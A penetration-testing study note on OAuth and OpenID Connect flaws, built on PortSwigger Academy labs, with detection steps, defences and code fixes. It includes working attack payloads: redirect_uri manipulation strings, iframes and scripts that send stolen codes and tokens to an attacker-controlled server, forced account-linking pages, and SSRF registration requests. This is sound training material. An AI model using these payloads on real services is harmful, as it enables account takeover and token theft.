# OAuth authentication vulnerabilities

[Back to index](../README.md) | Source: PortSwigger Web Security Academy, *OAuth authentication*

Placeholders: `TARGET` is the client application, `OAUTH-SERVER` is the OAuth service, `CLIENT-ID` is the application's identifier, `EXPLOIT-SERVER` is a server you control and `COLLABORATOR` is your Burp Collaborator domain.

## Description

OAuth 2.0 lets an application ask for access to a user's data on another service without knowing their password. Many sites also use it to log in ("Log in with..."), although it was not designed for that. **OpenID Connect** adds an identity layer: the `openid` scope and an `id_token` (a signed JWT).

| Participant | Who it is |
| --- | --- |
| Client application | The website that wants the data |
| Resource owner | The user |
| OAuth service | Whoever has the account and gives the permission |

| Flow | `response_type` | How the token arrives |
| --- | --- | --- |
| Authorization code | `code` | The browser receives a **code**. The server exchanges it for the token, using its secret |
| Implicit | `token` | The browser receives the **token** directly, in the URL fragment (`#`) |

The implicit flow is discouraged: RFC 9700 advises against it, and OAuth 2.1 removes it. Use the code flow with PKCE.

The specification leaves many optional protections, so faults are common on both sides:

| Side | Typical faults |
| --- | --- |
| Client application | Trusts data sent by the browser, does not use `state` |
| OAuth service | Validates `redirect_uri` or `scope` badly, registers clients without authentication, does not verify emails |

## How to detect it

1. Log in with the external service, with the proxy on, and look for the initial request:

```http
GET /authorization?client_id=CLIENT-ID&redirect_uri=https://TARGET/callback&response_type=code&scope=openid%20profile&state=RANDOM HTTP/1.1
Host: OAUTH-SERVER
```

2. Request the configuration of the service:

```text
/.well-known/oauth-authorization-server
/.well-known/openid-configuration
```

3. Review each parameter:

| Observation | Try |
| --- | --- |
| `state` is missing, or can be removed | CSRF, forced account linking |
| `response_type=token` | Change the data that the browser sends to the application |
| `redirect_uri` accepts changes | Steal the code or token |
| `registration_endpoint` in the configuration | Register a client without authentication, SSRF |
| `request_uri` supported | SSRF, or avoiding the validation of other parameters |

**Tests for `redirect_uri`**

```text
https://EXPLOIT-SERVER
https://TARGET/callback/../another-path
https://TARGET/callback?x=1
https://TARGET.EXPLOIT-SERVER
https://localhost.EXPLOIT-SERVER
https://TARGET &@EXPLOIT-SERVER#@TARGET/
```

Also try sending the parameter twice, and changing `response_mode` (`query`, `fragment`, `web_message`): it can change the validation.

## How to fix or prevent it

**OAuth service**

1. Register the permitted `redirect_uri` values and compare them **exactly**, byte by byte.
2. Support PKCE and require it, at least for public clients.
3. Check that the token belongs to the `client_id` that uses it, and that the `scope` has not grown.
4. Require authentication to register clients, and do not request the URLs they send without controls.

**Client application**

1. Use the authorization code flow, with PKCE and a `state` linked to the session.
2. Send `redirect_uri` also in the exchange for the token.
3. Obtain the identity from the OAuth service, never from data sent by the browser.
4. Validate the `id_token` completely: signature, issuer, audience, expiration and `nonce`.
5. Avoid leaking the code through `Referer` or in scripts.

Vulnerable:

```javascript
app.post('/authenticate', (req, res) => {
  req.session.user = req.body.email;
  res.redirect('/');
});
```

Fixed:

```javascript
app.get('/callback', async (req, res) => {
  if (!req.query.state || req.query.state !== req.session.oauthState) return res.sendStatus(403);
  delete req.session.oauthState;
  const tokens = await exchangeCode(req.query.code, req.session.pkceVerifier);
  const claims = await verifyIdToken(tokens.id_token, req.session.oidcNonce);
  req.session.user = await findUserByProviderId(claims.iss, claims.sub);
  res.redirect('/');
});
```

## Techniques and payloads

### 1. Change the identity in the implicit flow

**When:** after the OAuth flow, the browser sends a `POST` with the email and the token to the application.

**Identify:** change only the email. If there is no error, the application does not compare it with the token.

```http
POST /authenticate HTTP/1.1
Host: TARGET
Content-Type: application/json

{"email":"victim@example.com","username":"victim","token":"YOUR-TOKEN"}
```

Lab: Authentication bypass via OAuth implicit flow (Apprentice)

### 2. Force account linking (no `state`)

**When:** the site lets you link a social profile to an existing account, and the request has no `state`.

**Method:** start the linking with **your** profile, intercept the callback, copy it and **drop** the request so that the code is not used. The victim completes it with their session:

```html
<iframe src="https://TARGET/oauth-linking?code=YOUR-UNUSED-CODE"></iframe>
```

Your profile is linked to the victim's account, and you log in with it. If the session cookie is `SameSite=Lax`, an iframe does not send it: use top-level navigation instead.

Lab: Forced OAuth profile linking (Practitioner)

### 3. Steal the code with `redirect_uri`

**When:** the service accepts any address.

**Identify:** change it to your server, and look for `?code=` in your log.

```html
<iframe src="https://OAUTH-SERVER/auth?client_id=CLIENT-ID&redirect_uri=https://EXPLOIT-SERVER&response_type=code&scope=openid%20profile%20email"></iframe>
```

Use the code at the application's real callback: `https://TARGET/oauth-callback?code=STOLEN-CODE`. You do not need the application's secret, because the application makes the exchange. Neither `state` nor PKCE prevents this, because the attacker starts the flow and knows both values.

Lab: OAuth account hijacking via redirect_uri (Practitioner)

### 4. Allowed domain + open redirect

**When:** only the application's domain is accepted, but the path can be changed with `/../`.

**Identify:** find an open redirect on the application, and join both:

```text
redirect_uri=https://TARGET/oauth-callback/../article/next?path=https://EXPLOIT-SERVER/exploit
```

With `response_type=token`, the token is in the fragment, which **survives redirects** but is not sent to the server. A script on your page has to read it:

```html
<script>
if (document.location.hash) location = '/?' + document.location.hash.slice(1);
</script>
```

With the token you can call the API directly (`GET /me` with `Authorization: Bearer`), and see data that the website does not show.

Lab: Stealing OAuth access tokens via an open redirect (Practitioner)

### 5. Allowed domain + page that leaks the URL

**When:** there is no open redirect, but some page on the domain sends its own URL elsewhere.

**Identify:** look for `postMessage(..., '*')` with `window.location.href`.

```html
<iframe src="https://OAUTH-SERVER/auth?client_id=CLIENT-ID&redirect_uri=https://TARGET/oauth-callback/../article/reply/form&response_type=token&scope=openid%20profile%20email"></iframe>
<script>
addEventListener('message', e => fetch('/' + encodeURIComponent(JSON.stringify(e.data))));
</script>
```

Other pages useful as a "bridge": one with XSS, or with HTML injection (an external image may leak the code through `Referer`).

Lab: Stealing OAuth access tokens via a proxy page (Expert)

### 6. SSRF with dynamic client registration

**When:** `/.well-known/openid-configuration` shows a registration endpoint, and it does not ask for authentication.

```http
POST /reg HTTP/1.1
Host: OAUTH-SERVER
Content-Type: application/json

{"redirect_uris":["https://example.com"],"logo_uri":"https://COLLABORATOR"}
```

**Identify:** request `/client/CLIENT-ID/logo` with the new identifier, and look at Collaborator. If it arrives, change the URL for an internal one. Also test `jwks_uri`, `policy_uri` and `sector_identifier_uri`.

Lab: SSRF via OpenID dynamic client registration (Practitioner)

### 7. Without a dedicated lab

- **Scope upgrade:** add `&scope=openid%20email%20profile` when exchanging the code, or when calling `/userinfo` with a token, and see whether you get more data.
- **Unverified email:** register an account in the OAuth service with the victim's email. If the service does not verify it, the application may log you in as the victim.
- **`request_uri`:** `&request_uri=https://COLLABORATOR/x.jwt` can cause SSRF. Parameters inside the JWT are sometimes validated less.

## Beyond the Academy

Additions that do not come from the Academy.

### Pre-account takeover

1. The attacker registers on the application with the victim's email and a password.
2. The victim later logs in with OAuth, and the application joins both accounts.
3. The attacker keeps access with their password.

Test it with two of your own accounts. The opposite order is also interesting.

### PKCE

| Test | Fault |
| --- | --- |
| Remove `code_challenge` | PKCE is not mandatory |
| Send `code_challenge_method=plain` | Downgrade |
| Exchange the code without `code_verifier` | Not checked |

### More checks

- Use the same code twice. It should fail, and revoke the tokens obtained.
- Use a code issued for another `client_id`.
- Use a token issued for application A in application B. If B accepts it, any malicious application can log in as its users.
- See whether the tokens keep working after logging out or changing the password.
- Identify the user by `sub` and not by email: emails can change or be reused.

### Device flow

With `/device_authorization`, the attacker generates a code and convinces the victim to approve it on the real page. Check that the consent screen clearly shows the application and the permissions.

### Avoiding false positives

- The absence of `state` is not exploitable if PKCE or an OpenID `nonce` linked to the session is validated. Prove the complete attack.
- A `redirect_uri` that accepts another path on the same domain needs a second fault to have impact.
- `client_id` is public. `client_secret` is not: if it appears in JavaScript or in a mobile application, report it.

## Review questions

Self-check questions on the causes, limits and defences of this topic. Click one to see its answer.

<details>
<summary>What does each of <code>state</code>, PKCE and <code>nonce</code> protect?</summary>

`state` ties the response to the browser session that started the flow, against CSRF. PKCE ties the code to the client that requested it, so a stolen code cannot be exchanged without the verifier. `nonce` ties the `id_token` to that login, against replay and injection of tokens.

</details>

<details>
<summary>Why does PKCE not stop code theft through a weak <code>redirect_uri</code>?</summary>

The attacker starts the flow in their own session, so the application stores a verifier that matches the challenge. The victim only authorizes that request. The stolen code is then used in the attacker's session, where everything matches. The exact comparison of `redirect_uri` is what prevents it.

</details>

<details>
<summary>Why is a valid access token not proof of identity?</summary>

It shows that some user granted access to some application. If the client accepts any valid token, a malicious application can reuse the tokens of its own users to log in as them elsewhere. An `id_token` with a checked `aud` is designed for this purpose.

</details>

<details>
<summary>Why should accounts be linked by <code>iss</code> and <code>sub</code> instead of email?</summary>

An email can be unverified, change or be assigned to another person, and not all providers check it. `sub` is stable and unique within one issuer, so both values are needed. Linking by email alone allows account takeover through a provider that accepts unverified addresses.

</details>

## References

- [Hidden OAuth Attack Vectors](https://portswigger.net/research/hidden-oauth-attack-vectors)
